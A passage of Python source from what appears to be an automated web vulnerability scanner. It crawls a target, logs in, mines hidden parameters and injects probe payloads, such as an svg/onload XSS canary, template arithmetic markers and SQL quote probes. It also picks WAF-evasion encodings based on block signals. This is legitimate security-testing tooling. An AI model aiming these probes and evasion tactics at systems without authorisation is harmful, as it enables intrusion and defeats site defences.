            if re.sub(r"\d+", "", rtext) == re.sub(r"\d+", "", base.text or ""):
                continue
            if abs(nsig - bsig) <= max(200, int(0.4 * bsig)):
                return [WebFinding("idor", "medium", ip.base.url, ip.name,
                        f"object-id enumeration: changing {ip.name}={val!r} to {nb!r} returned a "
                        f"DIFFERENT but similarly-shaped 200 object (sig {bsig}->{nsig}) — potential "
                        f"IDOR/BOLA; confirm cross-account access with a second identity.",
                        "id-enumeration", 0.55, verified=False)]
        return []

    _STATIC_EXT = (".css", ".js", ".mjs", ".map", ".png", ".jpg", ".jpeg", ".gif", ".svg",
                   ".ico", ".woff", ".woff2", ".ttf", ".eot", ".webp", ".avif", ".mp4",
                   ".webm", ".pdf", ".webmanifest", "manifest.json")

    @staticmethod
    def _is_static_asset(url: str, base_resp) -> bool:
        """A static asset (css/js/image/font/manifest) has no server-side query logic; actively
        fuzzing it — especially deep-parsing a .json file's fields — yields phantom boolean-diff
        'SQLi' (manifest.json short_name/name, google-fonts /css?family=…). Detect by extension
        or by a static baseline content-type."""
        try:
            path = _url.urlsplit(url).path.lower()
        except Exception:
            path = (url or "").lower()
        if path.endswith(ActiveAuditor._STATIC_EXT):
            return True
        ct = ""
        try:
            ct = (base_resp.headers or {}).get("content-type", "").lower()
        except Exception:
            pass
        return any(s in ct for s in ("text/css", "image/", "font/", "javascript",
                                     "application/manifest", "application/font"))

    async def audit_point(self, ip: InsertionPoint) -> list[WebFinding]:
        if not hasattr(self, "coverage"):
            self.coverage = []
        record = self._coverage_point(ip)
        self.coverage.append(record)
        try:
            base = await self.client.send(ip.base)
        except Exception as exc:
            record.update(status="error", reason="baseline_failed", errors=[{"stage": "baseline", "error_type": type(exc).__name__}])
            return []
        record["baseline_status"] = getattr(base, "first_status", 0) or base.status
        record["baseline_error"] = bool(base.error) or not base.status or base.status >= 500
        if base.error or not base.status or base.status >= 500:
            record.update(status="error", reason="baseline_unusable")
            return []
        if base.status in _BLOCK_STATUS or not 200 <= base.status < 300:
            record.update(status="blocked", reason="baseline_http_" + str(base.status))
            return []
        found: list[WebFinding] = []
        # FP-GUARD: never run injection checks on a static asset (css/js/image/font/manifest.json).
        # Deep-fuzzing those produces phantom boolean-diff "SQLi" — the manifest.json field and
        # google-fonts /css?family= false positives seen on the brokencrystals run.
        if self._is_static_asset(ip.base.url, base):
            record.update(status="skipped", reason="static_asset")
            logger.debug(f"[web_audit] FP-guard: skipping active injection on static asset {ip.base.url}")
            return found
        if not hasattr(self, "detector_cells"):
            self.detector_cells = []
        _op_id = record.get("operation_id") or record.get("request_id") or ""
        _meth = record.get("method") or "GET"
        for check in (self._sqli, self._nosql, self._xss, self._lfi, self._ssti, self._cmdi,
                      self._code_injection, self._open_redirect, self._crlf, self._ssrf_inband,
                      self._ssi, self._ldap_xpath, self._hpp, self._xml_injection, self._mail_header,
                      self._xxe, self._host_header, self._cache_poison, self._csrf, self._mass_assign,
                      self._bola, self._oast):
            _det_name = check.__name__.lstrip("_")
            try:
                _res = await check(ip, base)
                found += _res
                record["checks_completed"] += 1
                self.detector_cells.append({
                    "endpoint": _op_id,
                    "method": _meth,
                    "param": ip.name,
                    "detector": _det_name,
                    "state": "finding" if _res else "no_finding",
                    "reason": "",
                })
            except Exception as exc:
                record["errors"].append({"stage": check.__name__, "error_type": type(exc).__name__})
                self.detector_cells.append({
                    "endpoint": _op_id,
                    "method": _meth,
                    "param": ip.name,
                    "detector": _det_name,
                    "state": "error",
                    "reason": type(exc).__name__,
                })
        record["status"] = "error" if record["errors"] else "findings" if found else "completed_calls"
        if record["errors"]:
            record["reason"] = "detector_failed"
        return found

    @staticmethod
    def _coverage_point(ip):
        from agenticscanner.infra.identity_coverage import identity_operation_id
        record = {"request_id": _hashlib.sha256(ip.base.key().encode()).hexdigest()[:20],
                "method": ip.base.method.upper(),
                "kind": ip.kind, "param": ip.name, "status": "not_attempted", "reason": "",
                "checks_completed": 0, "checks_total": 22, "errors": []}
        try:
            record["operation_id"] = identity_operation_id(ip.base.url, ip.base.method)
        except ValueError:
            pass  # Advisory planning cannot make an otherwise representable HTTP observation disappear.
        return record

    async def audit(self, points: list[InsertionPoint]) -> list[WebFinding]:
        """Active-scan every insertion point concurrently (the client caps real concurrency)."""
        pts = points[:self.max_points]
        self.coverage = []
        for point in points[self.max_points:]:
            record = self._coverage_point(point)
            record["reason"] = "point_budget"
            self.coverage.append(record)
        results = await asyncio.gather(*(self.audit_point(p) for p in pts), return_exceptions=True)
        out: list[WebFinding] = []
        seen = set()
        for point, r in zip(pts, results):
            if isinstance(r, BaseException):
                record = self._coverage_point(point)
                record.update(status="error", reason="point_failed", errors=[{"stage": "point", "error_type": type(r).__name__}])
                self.coverage.append(record)
            if isinstance(r, list):
                for f in r:
                    k = (f.category, f.param, _url.urlparse(f.url).path)
                    if k not in seen:
                        seen.add(k)
                        out.append(f)
        try:
            out += await self.correlate_oast()
        except Exception as exc:
            self.coverage.append({"status": "error", "reason": "oast_failed", "errors": [{"stage": "oast", "error_type": type(exc).__name__}]})
        return out


# ── authenticated crawl ──────────────────────────────────────────────────────
async def _establish_login(client: "HttpClient", login: dict) -> bool:
    """Log in before crawling so the audit reaches the POST-LOGIN attack surface. GETs the login
    page to pick up a CSRF/anti-forgery token, POSTs the credentials, and relies on the shared
    httpx cookie jar to carry the session into every subsequent crawl/audit request."""
    from agenticscanner.infra.auth_verification import (
        validate_login_verification, evaluate_login_verification, build_login_fields,
    )
    client.auth_verification = {"verified": False, "status": "unverified", "reason": "verification_required", "role": "unverified"}
    try:
        config = validate_login_verification(login.get("url") or login.get("login_url"), login.get("verify_url"),
                                             login.get("success_marker"), login.get("role", "user"))
        reset = getattr(client, "reset_auth_session", None)
        if reset is None:
            return False
        reset()
        anonymous = await client.send(Request(url=config["verify_url"]), follow_redirects=False)
        page = await client.send(Request(url=config["login_url"]), follow_redirects=False)
        if page.error or not 200 <= page.status < 300:
            return False
        fields = build_login_fields(page.text, str(login.get("user_field", "username")),
            str(login.get("pass_field", "password")), str(login.get("username", login.get("user", ""))),
            str(login.get("password", login.get("pass", ""))), str(login.get("extra_data", "")))
        posted = await client.send(Request(method="POST", url=config["login_url"], content_type="form",
            body=_url.urlencode(fields), headers={"Content-Type": "application/x-www-form-urlencoded"}), follow_redirects=False)
        if posted.error or not 200 <= posted.status < 400:
            return False
        authenticated = await client.send(Request(url=config["verify_url"]), follow_redirects=False)
        def observation(response):
            return {"status": response.status, "body": response.text, "headers": response.headers,
                    "url": response.url, "error": response.error}
        proof = evaluate_login_verification(config, observation(anonymous), observation(authenticated))
        client.auth_verification = proof
        return proof["verified"]
    except ValueError:
        return False


# ── second-order / stored XSS ────────────────────────────────────────────────
_STORE_SINK = re.compile(
    r"name|comment|message|body|content|text|title|subject|desc|bio|note|review|feedback|"
    r"author|nick|display|about|signature|status|post|reply|remark", re.I)


async def _detect_stored_xss(client, sm: "SiteMap", points: list,
                             max_inject: int = 8, max_pages: int = 15) -> list:
    """Second-order / stored XSS: inject a unique canary (with an executable break-out) into plausible
    stored-data sinks (form/body/query fields), then RE-FETCH the crawled pages and flag any canary
    that comes back UNESCAPED on a LATER request/page — i.e. persisted, not just echoed immediately.
    Non-destructive marker (svg/onload=confirm). Bounded + best-effort."""
    seeds = [p for p in points
             if p.kind in ("body", "query") and _STORE_SINK.search(p.name or "")][:max_inject]
    if not seeds:
        return []
    injected = {}                                  # canary -> InsertionPoint
    for p in seeds:
        canary = "zqsto" + format(abs(hash((p.name, p.base.url))) & 0xFFFFFF, "06x")
        marker = f'"><svg/onload=confirm(1)>{canary}'
        try:
            await client.send(p.mutate(marker))
            injected[canary] = p
        except Exception:
            pass
    if not injected:
        return []
    findings, seen = [], set()
    pages = [r for r in sm.requests if r.method == "GET"][:max_pages]
    for r in pages:
        try:
            resp = await client.send(Request(method="GET", url=r.url, headers=dict(r.headers)))
        except Exception:
            continue
        body = resp.text or ""
        for canary, p in injected.items():
            if canary not in body:
                continue
            # executable context? the raw '<svg/onload' survived (NOT HTML-escaped to &lt;svg)
            raw_ok = "<svg/onload=confirm(1)>" + canary in body or ("<svg/onload=" in body and canary in body)
            escaped = ("&lt;svg" in body) or ("&#x3c;svg" in body.lower())
            key = (p.name, _url.urlparse(r.url).path)
            if raw_ok and not escaped and key not in seen:
                seen.add(key)
                findings.append(WebFinding(
                    "xss", "high", r.url, p.name,
                    f"STORED / second-order XSS: a canary injected in {p.name!r} at {p.base.url} "
                    f"was reflected UNESCAPED in an executable context on {r.url} (persisted).",
                    "stored", 0.9, verified=True))
    return findings


async def _detect_second_order_ssti_sqli(client, sm: "SiteMap", points: list,
                                         max_inject: int = 6, max_pages: int = 12) -> list:
    """Second-order SSTI & SQLi: inject a non-destructive arithmetic template marker
    and a quote-based SQL probe into plausible stored-data sinks, then re-fetch
    crawled GET pages to detect persisted evaluation or backend SQL errors.
    """
    seeds = [p for p in points
             if p.kind in ("body", "query") and _STORE_SINK.search(p.name or "")][:max_inject]
    if not seeds:
        return []

    sql_err_re = re.compile(
        r"(?:you have an error in your sql syntax|sqlstate\[|sqlite3\.operationalerror|"
        r"postgresql.*error|ora-\d{4,5}|odbc.*sql server|unclosed quotation mark|"
        r"syntax error at or near)",
        re.IGNORECASE,
    )
    pages = [r for r in sm.requests if r.method == "GET"][:max_pages]

    baselines: dict[str, str] = {}
    for r in pages:
        try:
            bresp = await client.send(Request(method="GET", url=r.url, headers=dict(r.headers)))
            baselines[r.url] = bresp.text or ""
        except Exception:
            baselines[r.url] = ""

    findings: list[WebFinding] = []
    seen: set[tuple[str, str, str]] = set()
    for kind in ("ssti", "sqli"):
        injected: list[tuple[str, str, object]] = []
        for idx, p in enumerate(seeds):
            if kind == "ssti":
                a, b = 700 + idx, 131 + idx
                expected = str(a * b)
                tag = f"zqssti{idx}"
                payload = f"{tag}{{{{{a}*{b}}}}}"
            else:
                expected = f"zqsql{idx}"
                tag = expected
                payload = f"{tag}'"
            try:
                await client.send(p.mutate(payload))
                injected.append((expected, tag, p))
            except Exception:
                pass
        if not injected:
            continue
        for r in pages:
            try:
                resp = await client.send(Request(method="GET", url=r.url, headers=dict(r.headers)))
            except Exception:
                continue
            body = resp.text or ""
            base_body = baselines.get(r.url, "")
            for expected, tag, p in injected:
                key = (kind, p.name, _url.urlparse(r.url).path)
                if key in seen:
                    continue
                if kind == "ssti":
                    if f"{tag}{expected}" in body and f"{tag}{expected}" not in base_body:
                        seen.add(key)
                        findings.append(WebFinding(
                            "ssti", "high", r.url, p.name,
                            f"STORED / second-order SSTI: template marker injected in {p.name!r} at {p.base.url} "
                            f"evaluated to {expected!r} on {r.url}.",
                            "second_order_ssti", 0.9, verified=True,
                        ))
                elif kind == "sqli":
                    if sql_err_re.search(body) and not sql_err_re.search(base_body):
                        seen.add(key)
                        findings.append(WebFinding(
                            "sqli", "high", r.url, p.name,
                            f"SECOND-ORDER SQLi indicator: quote payload injected in {p.name!r} at {p.base.url} "
                            f"triggered a new SQL error signature on {r.url}.",
                            "second_order_sqli", 0.78, verified=False,
                        ))
    return findings


class _AuditObservedClient:
    """Account for failures even when optional discovery/detectors catch them."""
    def __init__(self, client):
        self.inner = client
        self.failures = 0
        self.errors = []
        self.waf_feedback: dict[str, dict] = {}

    def _record_waf_signal(self, request, status: int, body: str = "") -> None:
        if status not in {403, 406, 429} and not (status >= 400 and _WAF_SIG.search(body or "")):
            return
        try:
            origin = (_url.urlparse(request.url).netloc or "").lower()
        except Exception:
            origin = ""
        if not origin:
            return
        entry = self.waf_feedback.setdefault(origin, {"blocks": 0, "rate_limits": 0, "evasion_level": 0})
        if status == 429:
            entry["rate_limits"] += 1
        else:
            entry["blocks"] += 1
        total = entry["blocks"] + entry["rate_limits"]
        entry["evasion_level"] = 2 if total >= 6 else (1 if total >= 2 else 0)

    def preferred_evasion(self, url: str) -> list[str]:
        """Return ordered payload mutation strategy for *url* based on live WAF signals."""
        try:
            origin = (_url.urlparse(url).netloc or "").lower()
        except Exception:
            origin = ""
        level = (self.waf_feedback.get(origin) or {}).get("evasion_level", 0)
        if level >= 2:
            return ["double_url_encode", "comment_inline", "unicode", "case_variation"]
        if level == 1:
            return ["url_encode", "case_variation", "comment_inline"]
        return ["none"]

    def recommended_delay(self, url: str) -> float:
        """Return adaptive per-request delay (seconds) for *url* based on 429/WAF history."""
        try:
            origin = (_url.urlparse(url).netloc or "").lower()
        except Exception:
            origin = ""
        entry = self.waf_feedback.get(origin) or {}
        if not entry:
            return 0.0
        delay = entry.get("rate_limits", 0) * 1.0 + entry.get("blocks", 0) * 0.25
        return round(min(3.0, delay), 2)

    def waf_summary(self) -> dict:
        return {
            origin: {
                **stats,
                "preferred_evasion": self.preferred_evasion(f"http://{origin}/"),
                "recommended_delay": self.recommended_delay(f"http://{origin}/"),
            }
            for origin, stats in self.waf_feedback.items()
        }

    def __getattr__(self, name):
        return getattr(self.inner, name)

    def _failure(self, request, reason, error_type=None):
        self.failures += 1
        if len(self.errors) < 100:
            # Keep diagnostics typed without persisting sensitive URLs, response
            # bodies, credentials, or raw transport error messages.
            self.errors.append({"request_id": _hashlib.sha256(request.key().encode()).hexdigest()[:20],
                                "reason": reason, "error_type": error_type})

    async def send(self, request=None, **kwargs):
        # The optional scanner modules historically used an httpx-like call shape.
        # Normalize it here so every request still passes through the canonical
        # Request model and the same transport/failure accounting.
        if request is None:
            method = kwargs.pop("method", "GET")
            url = kwargs.pop("url", "")
            if not url:
                raise ValueError("request URL is required")
            headers = kwargs.pop("headers", None) or {}
            params = kwargs.pop("params", None)
            json_data = kwargs.pop("json", None)
            data = kwargs.pop("data", None)
            files = kwargs.pop("files", None)
            if params:
                query = params if isinstance(params, str) else _url.urlencode(params, doseq=True)
                url += ("&" if _url.urlparse(url).query else "?") + query
            body = None
            content_type = ""
            if files is not None:
                body, content_type = self._encode_multipart(files, data)
            elif json_data is not None:
                body = json.dumps(json_data)
                content_type = "json"
            elif data is not None:
                body = _url.urlencode(data, doseq=True) if isinstance(data, dict) else str(data)
                content_type = "form"
            request = Request(method=method, url=url, headers=dict(headers),
                              body=body, content_type=content_type)
            if content_type and not any(k.lower() == "content-type" for k in request.headers):
                request.headers["Content-Type"] = {
                    "form": "application/x-www-form-urlencoded",
                    "json": "application/json",
                }.get(content_type, content_type)
        try:
            response = await self.inner.send(request, **kwargs)
        except Exception as exc:
            self._failure(request, "transport_exception", type(exc).__name__)
            raise
        if response.error or not response.status:
            self._failure(request, "transport_error", "TransportError")
        elif response.status in {401, 403, 429}:
            self._failure(request, "http_blocked_" + str(response.status))
            self._record_waf_signal(request, response.status, getattr(response, "text", ""))
        elif response.status == 406 or (response.status >= 400 and _WAF_SIG.search(getattr(response, "text", "") or "")):
            self._record_waf_signal(request, response.status, getattr(response, "text", ""))
        return response

    @staticmethod
    def _encode_multipart(files: dict, data: dict = None) -> tuple[bytes, str]:
        """Encode multipart form data without corrupting arbitrary binary content."""
        import uuid
        boundary = uuid.uuid4().hex
        body = bytearray()

        def _text(value) -> str:
            return str(value).replace("\r", "").replace("\n", "").replace('"', "'")

        def _append(value: str) -> None:
            body.extend(value.encode("utf-8"))

        if data:
            for key, value in data.items():
                _append(f'--{boundary}\r\nContent-Disposition: form-data; name="{_text(key)}"\r\n\r\n')
                body.extend(str(value).encode("utf-8"))
                _append("\r\n")

        for field_name, file_info in files.items():
            if isinstance(file_info, tuple):
                if len(file_info) == 3:
                    filename, content, file_content_type = file_info
                elif len(file_info) == 2:
                    filename, content = file_info
                    file_content_type = "application/octet-stream"
                else:
                    filename, content, file_content_type = field_name, file_info[0], "application/octet-stream"
            else:
                filename, content, file_content_type = field_name, file_info, "application/octet-stream"
            _append(
                f'--{boundary}\r\nContent-Disposition: form-data; name="{_text(field_name)}"; '
                f'filename="{_text(filename)}"\r\nContent-Type: {_text(file_content_type)}\r\n\r\n'
            )
            body.extend(content if isinstance(content, bytes) else str(content).encode("utf-8"))
            _append("\r\n")

        _append(f"--{boundary}--\r\n")
        return bytes(body), f"multipart/form-data; boundary={boundary}"


# ── orchestrator (Layer 3) ──────────────────────────────────────────────────
async def run_web_audit(seed: str, oob=None, proxy: str = "", max_pages: int = 25,
                        max_points: int = 60, time_checks: bool = True,
                        headers: Optional[dict] = None, client: "HttpClient" = None,
                        login: Optional[dict] = None,
                        extra_requests: Optional[list] = None, crawl: bool = True,
                        timeout: float = 12.0) -> dict:
    """Crawl → passive audit → active audit a target and return structured findings.
    Pass `client` to inject a (mock) HttpClient for testing; otherwise a real one is created.
    Pass `login` = {url, username, password[, user_field, pass_field]} to authenticate first so the
    crawl reaches the post-login attack surface.
    Pass `extra_requests` = [{method,url,body,content_type,headers}] (e.g. OpenAPI/Swagger endpoints
    from api_discover, or XHR/fetch endpoints + SPA routes discovered by the headless render-crawl)
    to actively test API/JSON endpoints the HTML crawl can't reach.
    Pass `crawl=False` to SKIP the HTML BFS crawl (fetch only the seed) and audit just the seed +
    `extra_requests` — used for the targeted follow-up pass over render-crawl-discovered endpoints so
    the whole site isn't re-crawled a second time."""
    own_client = client is None
    if own_client:
        # Create TLS fingerprinted client for WAF evasion if configured
        tls_client = None
        if _TLS_CLIENT_AVAILABLE:
            tls_client = await create_tls_client(timeout=timeout)
        client = HttpClient(
            proxy=proxy, 
            default_headers=headers,
            tls_client=tls_client,
        )
        await client.__aenter__()
    client = _AuditObservedClient(client)
    stages = []
    findings: list[WebFinding] = []
    # Initialize the report state before the first await. Cooperative cancellation can
    # happen at any stage; the common reporting path below must still be able to emit
    # everything confirmed so far instead of the sync wrapper returning an empty scan.
    sm = SiteMap(seed=seed)
    points: list[InsertionPoint] = []
    aa: Optional[ActiveAuditor] = None
    passive_requests = 0
    passive_analyzed = 0
    passive_findings: list[WebFinding] = []
    passive_errors = []
    advanced_stage_by_id = {}
    cancelled = False
    try:
        if login and login.get("url", login.get("login_url")):
            try:
                if not await _establish_login(client, login):
                    stages.append({"stage": "login", "status": "error", "reason": "login_not_established"})
            except Exception as e:
                stages.append({"stage": "login", "status": "error", "error_type": type(e).__name__})
        # crawl=False → fetch only the seed (max_pages=1) so a targeted follow-up pass audits just the
        # seed + extra_requests (render-crawl-discovered endpoints) without re-crawling the whole site.
        crawler = Crawler(client, max_pages=(max_pages if crawl else 1), max_depth=(3 if crawl else 0))
        if not crawl:
            async def no_discovery(_seed):
                return []
            crawler._seed_paths = no_discovery
        sm = await crawler.crawl(seed)
        # caller-injected requests (e.g. API endpoints from api_discover / an OpenAPI spec, or XHR/fetch
        # endpoints + SPA routes from the headless render-crawl) — added to the SiteMap so their
        # insertion points (incl. JSON body fields) get actively tested.
        for er in (extra_requests or []):
            try:
                rq = Request(method=(er.get("method") or "POST").upper(), url=er["url"],
                             body=er.get("body", "") or "",
                             content_type=er.get("content_type", "json"),
                             headers=er.get("headers", {}) or {})
                sm.requests.append(rq)
            except Exception as exc:
                stages.append({"stage": "extra_request", "status": "error", "error_type": type(exc).__name__})
        # HIDDEN-PARAMETER MINING (Arjun-style): discover unlinked GET params on param-less pages and
        # add them as new requests so their insertion points get actively tested. Env-gated + budgeted.
        try:
            import os as _osm
            import time as _tmine
            if _osm.getenv("WEB_AUDIT_PARAM_MINING", "true").lower() in ("true", "1", "yes"):
                _deadline = _tmine.time() + int(_osm.getenv("PARAM_MINING_BUDGET_S", "45"))
                _seen_keys = {r.key() for r in sm.requests}
                _cands = [r for r in list(sm.requests)
                          if r.method == "GET" and "?" not in (r.url or "")][:6]
                for _mr in _cands:
                    if _tmine.time() > _deadline:
                        break
                    _names = await mine_hidden_params(client, _mr, sm.responses.get(_mr.key()))
                    for _n in _names:
                        _pp = _url.urlparse(_mr.url)
                        _pairs = _url.parse_qsl(_pp.query, keep_blank_values=True) + [(_n, "1")]
                        _nr = Request(method="GET",
                                      url=_pp._replace(query=_url.urlencode(_pairs)).geturl(),
                                      headers=dict(_mr.headers))
                        if _nr.key() not in _seen_keys:
                            sm.requests.append(_nr)
                            _seen_keys.add(_nr.key())
                    if _names:
                        logger.info(f"[web_audit] param-mining found {len(_names)} hidden param(s) on "
                                    f"{_mr.url}: {_names}")
        except Exception as _pme:
            stages.append({"stage": "param_mining", "status": "error", "error_type": type(_pme).__name__})
        pa = PassiveAuditor()
        for req in sm.requests:
            resp = sm.responses.get(req.key())
            if resp is not None:
                passive_requests += 1
                try:
                    response_findings = pa.analyze(req, resp)
                    passive_analyzed += 1
                    passive_findings.extend(response_findings)
                    findings.extend(response_findings)
                except Exception as exc:
                    passive_errors.append({"error_type": type(exc).__name__})
        if passive_errors:
            stages.append({
                "stage": "passive_analysis",
                "status": "error",
                "error_count": len(passive_errors),
            })
        heavy: dict = {}     # query/body/path — the high-value points, kept per endpoint+param
        light: dict = {}     # header/cookie — test ONCE across the whole host (host-wide), not per page
        for req in sm.requests:
            for ip in enumerate_insertion_points(req):
                if ip.kind in ("query", "body", "path"):
                    k = (ip.kind, ip.name, req.key())
                    cur = heavy.get(k)
                    # prefer a valid, testable value (id=2 over id=0/empty) so boolean/quote
                    # differentials actually differ — testing an empty record finds nothing.
                    if cur is None or _value_score(ip.original) > _value_score(cur.original):
                        heavy[k] = ip
                else:
                    light.setdefault((ip.kind, ip.name), ip)
        # heavy points FIRST so the budget is spent on real params, not 150 header duplicates.
        points = list(heavy.values()) + list(light.values())
        print(f"[web_audit] active audit: {len(points)} insertion point(s) to test")
        aa = ActiveAuditor(client, oob=oob, time_checks=time_checks, max_points=max_points)
        findings += await aa.audit(points)
        print(f"[web_audit] active audit complete: {len(findings)} finding(s) so far")
        # SECOND-ORDER / STORED XSS: inject a canary into stored-data sinks, then re-fetch pages and
        # flag any canary that comes back UNESCAPED on a LATER request/page (env-gated + budgeted).
        try:
            import os as _osx
            if _osx.getenv("WEB_AUDIT_STORED_XSS", "true").lower() in ("true", "1", "yes"):
                findings += await _detect_stored_xss(client, sm, points)
        except Exception as _sxe:
            stages.append({"stage": "stored_xss", "status": "error", "error_type": type(_sxe).__name__})

        try:
            import os as _os2
            if _os2.getenv("WEB_AUDIT_SECOND_ORDER", "true").lower() in ("true", "1", "yes"):
                findings += await _detect_second_order_ssti_sqli(client, sm, points)
        except Exception as _soe:
            stages.append({"stage": "second_order", "status": "error", "error_type": type(_soe).__name__})

        try:
            import os as _osb
            if _osb.getenv("WEB_AUDIT_BUSINESS_LOGIC", "true").lower() in ("true", "1", "yes"):
                from agenticscanner.scanners.business_logic_probes import (
                    probe_access_control_bypass,
                    probe_business_logic,
                )
                for _bf in await probe_business_logic(client, points):
                    findings.append(WebFinding(
                        _bf.category, _bf.severity, _bf.url, _bf.param,
                        _bf.evidence, _bf.technique, _bf.confidence, verified=_bf.verified,
                    ))
                _ac_urls = list({r.url for r in sm.requests if r.method == "GET"})[:10]
                for _af in await probe_access_control_bypass(client, _ac_urls):
                    findings.append(WebFinding(
                        _af.category, _af.severity, _af.url, _af.param,
                        _af.evidence, _af.technique, _af.confidence, verified=_af.verified,
                    ))
        except Exception as _ble:
            stages.append({"stage": "business_logic", "status": "error", "error_type": type(_ble).__name__})

        # ===== ADVANCED SCANNERS (Burp Pro parity) =====
        # Collect all discovered URLs for advanced scanning
        all_urls = list({r.url for r in sm.requests if r.method == "GET"})
        all_urls = list(set(all_urls))[:100]  # Cap

        # Collect insertion points for parameter-based scanners
        param_targets = []
        for r in sm.requests:
            for ip in enumerate_insertion_points(r):
                if ip.kind in ("query", "body"):
                    param_targets.append((r.url, ip.name))
        param_targets = list(set(param_targets))[:50]
        grouped_param_map: dict[str, list[str]] = {}
        for _u, _p in param_targets:
            _plist = grouped_param_map.setdefault(_u, [])
            if _p not in _plist:
                _plist.append(_p)
        grouped_param_targets = list(grouped_param_map.items())
        sqli_targets = []
        for r in sm.requests:
            for ip in enumerate_insertion_points(r):
                if ip.kind in ("query", "body"):
                    sqli_targets.append((r.url, ip.name, r.method))
        sqli_targets = list(set(sqli_targets))[:50]

        # File upload targets
        upload_targets = []
        for r in sm.requests:
            if r.method == "POST":
                for ip in enumerate_insertion_points(r):
                    if (ip.kind == "body" and
                            (r.content_type.startswith("multipart/form-data") or _UPLOAD_FIELD.search(ip.name))):
                        upload_targets.append((r.url, ip.name))
        upload_targets = list(set(upload_targets))[:20]

        # OAST domain for blind vulnerabilities
        oast_domain = getattr(client, "oast_domain", None) or os.getenv("OAST_DOMAIN")

        # Targeted no-crawl passes must touch only the seed and explicit extra_requests.
        # Advanced modules perform their own discovery and are therefore full-crawl-only.
        _js_discovered: dict = {"endpoints": set(), "hosts": set()}
        advanced_scanners = [] if not crawl else [
            ("graphql", lambda: scan_graphql(client, seed)),
            ("http_smuggling", lambda: scan_http_smuggling(client, all_urls)),
            ("deserialization", lambda: scan_deserialization(client, grouped_param_targets)),
            ("prototype_pollution", lambda: scan_prototype_pollution(client, grouped_param_targets)),
            ("auth_flaws", lambda: scan_auth_flaws(client, all_urls)),
            ("websocket", lambda: scan_websocket(seed)),
            ("cache_deception", lambda: scan_cache_deception(client, all_urls)),
            ("dom_clobbering", lambda: scan_dom_clobbering(client, all_urls)),
            ("postmessage", lambda: scan_postmessage(client, all_urls)),
            ("race_conditions", lambda: scan_race_conditions(client, [{"url": u} for u in all_urls[:10]])),
            ("file_upload", lambda: scan_file_upload(client, upload_targets)),
            ("subdomain_takeover", lambda: scan_subdomain_takeover([_url.urlparse(u).netloc for u in all_urls if _url.urlparse(u).netloc])),
            ("tech_fingerprinting", lambda: scan_tech_fingerprinting(client, all_urls)),
            ("js_analysis", lambda: scan_js_analysis(client, all_urls, discovered_out=_js_discovered)),
            ("advanced_ssrf", lambda: scan_advanced_ssrf(client, param_targets, oast_domain)),
            ("advanced_xxe", lambda: scan_advanced_xxe(client, param_targets, oast_domain)),
            ("advanced_ssti", lambda: scan_advanced_ssti(client, param_targets, oast_domain)),
            ("advanced_sqli", lambda: scan_advanced_sqli(client, sqli_targets)),
            ("advanced_xss", lambda: scan_advanced_xss(client, param_targets, oast_domain)),
            ("api_security", lambda: scan_api_security(client, seed, all_urls)),
        ]

        for name, scanner_func in advanced_scanners:
            try:
                import os as _os_adv
                if _os_adv.getenv(f"WEB_AUDIT_{name.upper()}", "true").lower() in ("true", "1", "yes"):
                    print(f"[web_audit] advanced: {name}...")
                    failures_before = client.failures
                    advanced_findings = await scanner_func()
                    print(f"[web_audit] advanced: {name} done ({len(advanced_findings)} findings)")
                    # Convert to WebFinding format and retain stage lineage so
                    # candidate counts can be reconciled after global dedup.
                    for af in advanced_findings:
                        if hasattr(af, 'to_dict'):
                            d = af.to_dict()
                            finding = WebFinding(
                                category=d.get("category", name),
                                severity=d.get("severity", "medium"),
                                url=d.get("url", seed),
                                param=d.get("param", ""),
                                evidence=d.get("evidence", ""),
                                technique=d.get("technique", name),
                                confidence=d.get("confidence", 0.7),
                                verified=d.get("verified", False)
                            )
                            advanced_stage_by_id[id(finding)] = name
                            findings.append(finding)
                    transport_errors = client.failures - failures_before
                    stage = {"stage": name,
                             "status": "error" if transport_errors else "completed",
                             "candidates": len(advanced_findings),
                             "findings": len(advanced_findings)}
                    if transport_errors:
                        stage["error_count"] = transport_errors
                    stages.append(stage)
            except Exception as _adv_e:
                stages.append({"stage": name, "status": "error", "error_type": type(_adv_e).__name__})
                logger.debug(f"Advanced scanner {name} failed: {_adv_e}")

    except asyncio.CancelledError:
        # The sync wall-clock wrapper cancels the task on expiry. Do not re-raise:
        # finish the common report path so confirmed findings and coverage survive.
        cancelled = True
        stages.append({"stage": "overall_timeout", "status": "error", "reason": "cancelled"})
    finally:
        if own_client:
            await client.__aexit__(None, None, None)
    # Dedup passive observations per host, but retain identical techniques on
    # distinct active endpoints instead of silently losing those results.
    uniq: dict = {}
    for f in findings:
        parsed = _url.urlparse(f.url or "")
        location = parsed.netloc.lower() if f.category in {"headers", "tech_fingerprint"} \
            else (parsed.netloc + parsed.path).lower()
        k = (f.category, f.technique, f.param, f.evidence[:60], location)
        if k not in uniq or f.confidence > uniq[k].confidence:
            uniq[k] = f
    fl = sorted(uniq.values(), key=lambda f: (-f.confidence, f.category))
    emitted_by_stage = {}
    for finding in fl:
        stage_name = advanced_stage_by_id.get(id(finding))
        if stage_name:
            emitted_by_stage[stage_name] = emitted_by_stage.get(stage_name, 0) + 1
    for stage in stages:
        if "candidates" in stage:
            stage["findings"] = emitted_by_stage.get(stage["stage"], 0)
    pages = len({_url.urlparse(r.url).path for r in sm.requests})
    # Surface EVERY crawled same-host URL (GET) — this includes the robots.txt/sitemap seed paths
    # (e.g. a CTF's Disallow stage dir) that carry no finding of their own. Without this the engine
    # never learns those pages exist and multi-stage progression stalls. Deduped, capped.
    seed_host = _url.urlparse(seed).netloc
    discovered: list[str] = []
    _seen_disc: set = set()
    for r in sm.requests:
        if r.method != "GET":
            continue
        u = (r.url or "").split("#")[0]
        if u and u not in _seen_disc and _url.urlparse(u).netloc == seed_host:
            _seen_disc.add(u)
            discovered.append(u)
        if len(discovered) >= 200:
            break
    active_points = aa.coverage if aa is not None else []
    authentication = getattr(client, "auth_verification", {"verified": False, "status": "unverified", "reason": "not_requested", "role": "unverified"})
    for point in active_points:
        point["identity"] = authentication["role"] if authentication["verified"] else "unverified"
    incomplete = (sm.coverage["status"] == "incomplete" 
                      or any(s.get("status") == "error" for s in stages)
                      or bool(client.failures)
                  or any(point["status"] in {"error", "blocked", "not_attempted"} for point in active_points))
    coverage = {"status": "incomplete" if incomplete else "completed_configured_work",
                "authentication": authentication,
                "crawl": sm.coverage,
                "passive": {
                    "responses_available": passive_requests,
                    "responses_analyzed": passive_analyzed,
                    "findings": len(passive_findings),
                    "finding_categories": sorted({finding.category for finding in passive_findings}),
                    "errors": passive_errors[:100],
                },
                "active": {"points": active_points}, "stages": stages,
